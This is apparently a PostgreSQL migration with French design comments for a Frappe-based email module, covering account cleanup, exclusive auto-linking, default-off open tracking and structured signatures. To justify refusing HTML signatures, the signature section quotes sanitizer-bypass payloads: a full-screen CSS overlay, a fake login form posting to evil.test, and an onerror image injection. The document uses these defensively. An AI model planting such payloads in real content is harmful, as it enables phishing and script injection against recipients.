-- ═══════════════════════════════════════════════════════════════════════════
-- Signature, suivi d'ouverture, et le rattachement automatique rendu exclusif
-- ═══════════════════════════════════════════════════════════════════════════
--
-- Trois ajouts, et une réparation. Chacun ferme un défaut CONSTATÉ contre le
-- source de Frappe 15.117.0 ou en direct sur la machine de recette.

-- ── 1. LE COMPTE FRAPPE VIDE ────────────────────────────────────────────────
--
-- ⚠️  `createDocOnTarget` déballait une seconde fois une réponse déjà déballée
--     et rendait la CHAÎNE VIDE au lieu du nom du document. Toute boîte
--     déclarée avant ce correctif porte `compte_frappe = ''`.
--
--     La chaîne vide est le pire des deux mondes : elle est fausse comme `NULL`
--     mais ne se comporte pas comme lui. `comptesOrphelins` teste
--     `compte_frappe IS NOT NULL` — la chaîne vide entre donc dans l'ensemble
--     des comptes « connus » et aucun orphelin n'est jamais signalé. Côté
--     TypeScript, `if (b.compteFrappe)` la traite comme absente. Les deux
--     langages ne s'accordent pas sur ce qu'est une valeur absente, et le
--     module traverse cette frontière à chaque appel.
--
--     On la ramène à NULL, et une contrainte interdit qu'elle revienne.
UPDATE mail_boites SET compte_frappe = NULL WHERE compte_frappe = '';

ALTER TABLE mail_boites
  ADD CONSTRAINT mail_boites_compte_frappe_non_vide
  CHECK (compte_frappe IS NULL OR length(compte_frappe) > 0);

-- ── 2. LE RATTACHEMENT AUTOMATIQUE, EXCLUSIF PAR ENTREPRISE ────────────────
--
-- ⚠️  Le défaut le plus grave du premier lot. `documentFrappe` posait
--     `enable_automatic_linking: 1` sur CHAQUE compte. Frappe ne l'autorise que
--     sur un seul par site :
--
--       ValidationError: Automatic Linking can be activated only for one
--                        Email Account.
--
--     Reproduit en direct. Le défaut est invisible en développement mono-boîte
--     et se déclenche chez le PREMIER client qui ajoute `compta@` à côté de
--     `contact@` : sa deuxième boîte est refusée. Et le refus tombe à
--     `on_update`, donc APRÈS que la connexion IMAP a été testée avec succès —
--     l'utilisateur attend plusieurs secondes, voit « connexion réussie » se
--     transformer en erreur incompréhensible, et le module se révèle mono-boîte
--     sans l'avoir jamais annoncé.
--
--     Une seule boîte porte donc le drapeau, et c'est un choix explicite du
--     Dirigeant. L'index partiel le garantit en base plutôt qu'en TypeScript :
--     deux requêtes concurrentes ne peuvent pas en poser deux.
ALTER TABLE mail_boites
  ADD COLUMN IF NOT EXISTS adressage_direct boolean NOT NULL DEFAULT false;

CREATE UNIQUE INDEX IF NOT EXISTS mail_boites_adressage_direct_unique
  ON mail_boites (tenant_id) WHERE adressage_direct;

-- ── 3. LE SUIVI D'OUVERTURE, ÉTEINT PAR DÉFAUT ─────────────────────────────
--
-- ⚠️  `Email Account.track_email_status` vaut 1 chez Frappe (vérifié :
--     `frappe.new_doc("Email Account").track_email_status` → 1). Ne pas écrire
--     le champ revient donc à ACTIVER le suivi sans que personne ne l'ait
--     demandé.
--
--     Aujourd'hui c'est sans effet, parce que l'URL du traceur est fausse — mais
--     le jour où l'on corrigera `get_url()`, le suivi s'allumerait tout seul,
--     chez tous les clients, à l'occasion d'un correctif qui ne parle même pas
--     de suivi. Deux changements sans rapport apparent qui, combinés, déposent
--     un traceur chez les correspondants de tout le monde.
--
--     Poser un pixel chez un destinataire est un traitement de données dont le
--     client est responsable. C'est donc à LUI de l'activer, boîte par boîte, en
--     sachant ce qu'il fait.
ALTER TABLE mail_boites
  ADD COLUMN IF NOT EXISTS suivi_ouverture boolean NOT NULL DEFAULT false;

-- ── 4. LA SIGNATURE — DEUX NIVEAUX, ET IL EN FAUT DEUX ─────────────────────
--
-- Frappe ne sait modéliser ni l'un ni l'autre :
--   • `User.email_signature` est GLOBALE par personne : Pierre, qui écrit
--     depuis `pierre@` et depuis `compta@`, ne pourrait pas signer autrement ;
--   • `Email Account.signature` n'est lue que sur le compte `default_outgoing`
--     — donc jamais celle de la boîte qui envoie réellement.
--
-- ⚠️  Et de toute façon, AUCUNE des deux ne part : `email.make` force
--     `add_signature=False` (email.py:107), donc `before_save` n'appelle jamais
--     `set_signature_in_email_content`. Réparer la forme du HTML pour satisfaire
--     son `BeautifulSoup(...).find("div", {"class": "ql-editor read-mode"})` ne
--     changerait rien — c'est un cul-de-sac vérifié, où l'on peut passer une
--     journée sans obtenir le moindre message d'erreur.
--
-- La signature de BOÎTE porte l'identité de l'entreprise ou du service : elle
-- est la même pour les trois personnes de `compta@`. La signature de MEMBRE
-- porte la ligne nominative qui dit au destinataire à qui répondre. Se contenter
-- de l'une des deux paraît raisonnable et est faux dans les deux sens : sans
-- celle de boîte, chacun improvise ; sans celle de membre, `compta@` parle d'une
-- seule voix pour trois personnes.
--
-- ⚠️  DES CHAMPS, PAS DU HTML — et c'est la décision la plus importante du lot.
--
--     Le réflexe est d'offrir un éditeur riche et d'assainir le HTML reçu. On
--     l'écarte, preuves à l'appui, mesurées sur notre propre instance :
--
--       • `sanitize_html` de Frappe retire bien les scripts, mais laisse passer
--         `<style>`, `@import url(https://…)`,
--         `style="position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:99999"`
--         et `<form action="https://evil.test"><input>`. Une signature suffit
--         donc à recouvrir un écran d'un faux formulaire de connexion, SANS UNE
--         LIGNE DE JAVASCRIPT ;
--       • `frappe.db.set_value` contourne l'assainissement en entier :
--         `<img src=x onerror=alert(1)>` reste intact en base ;
--       • et écrire notre propre désinfecteur par liste blanche reviendrait à
--         entrer dans une course d'armements qui nous dépasse et dont nous
--         n'avons aucun besoin métier.
--
--     Une signature de PME est une carte de visite : un nom, une fonction, un
--     téléphone, un site. On stocke donc ces CHAMPS, chacun du texte simple, et
--     on compose le HTML nous-mêmes à l'envoi. Ce qu'un client collerait comme
--     balise devient du texte littéral et s'affiche tel quel — visible, inerte,
--     et corrigeable par lui.
--
--     Le prix, assumé : pas de mise en forme libre. Le logo passe par une URL
--     https, validée, jamais par un `data:` ni un téléversement — ce qui évite
--     du même coup la troncature silencieuse que produirait un logo encodé dans
--     un champ compté en OCTETS, comme l'est `User.email_signature`.
ALTER TABLE mail_boites
  ADD COLUMN IF NOT EXISTS signature       jsonb,
  ADD COLUMN IF NOT EXISTS signature_active boolean NOT NULL DEFAULT false;

-- La signature nominative du membre, dans la même forme structurée.
ALTER TABLE mail_boite_membres
  ADD COLUMN IF NOT EXISTS signature jsonb;

-- Le propriétaire d'une boîte personnelle n'est pas dans `mail_boite_membres` :
-- sa signature nominative n'aurait nulle part où vivre. On la porte donc aussi
-- sur la boîte, dans une seconde colonne — un titulaire unique n'a pas besoin
-- d'une table de membres pour lui seul.
ALTER TABLE mail_boites
  ADD COLUMN IF NOT EXISTS signature_titulaire jsonb;

-- ── 5. LES INDEX DES REQUÊTES RÉELLEMENT ÉMISES ────────────────────────────
--
-- `peutRelever` et `peutEnvoyerDepuis` posent tous deux un
-- `EXISTS (SELECT 1 FROM mail_boite_membres WHERE boite_id = … AND user_id = …)`.
-- La clé primaire est `(boite_id, user_id)` : elle sert cette sous-requête. Mais
-- `boitesRelevees` part de l'utilisateur, pas de la boîte — l'index existant
-- `(tenant_id, user_id)` couvre ce sens.
--
-- Ce qui manque est le tri de l'écran de réglages, qui lit toutes les boîtes du
-- tenant ordonnées par portée puis libellé.
CREATE INDEX IF NOT EXISTS mail_boites_tri_idx
  ON mail_boites (tenant_id, portee, libelle);

COMMENT ON COLUMN mail_boites.adressage_direct IS
  'Frappe n''autorise enable_automatic_linking que sur UN compte par site. L''index partiel le garantit.';
COMMENT ON COLUMN mail_boites.suivi_ouverture IS
  'Pixel de suivi chez le destinataire. Éteint par défaut : c''est un traitement dont le client est responsable.';
COMMENT ON COLUMN mail_boites.signature IS
  'Champs structurés, jamais du HTML : on compose nous-mêmes. Frappe n''applique aucune signature (email.make force add_signature=False).';
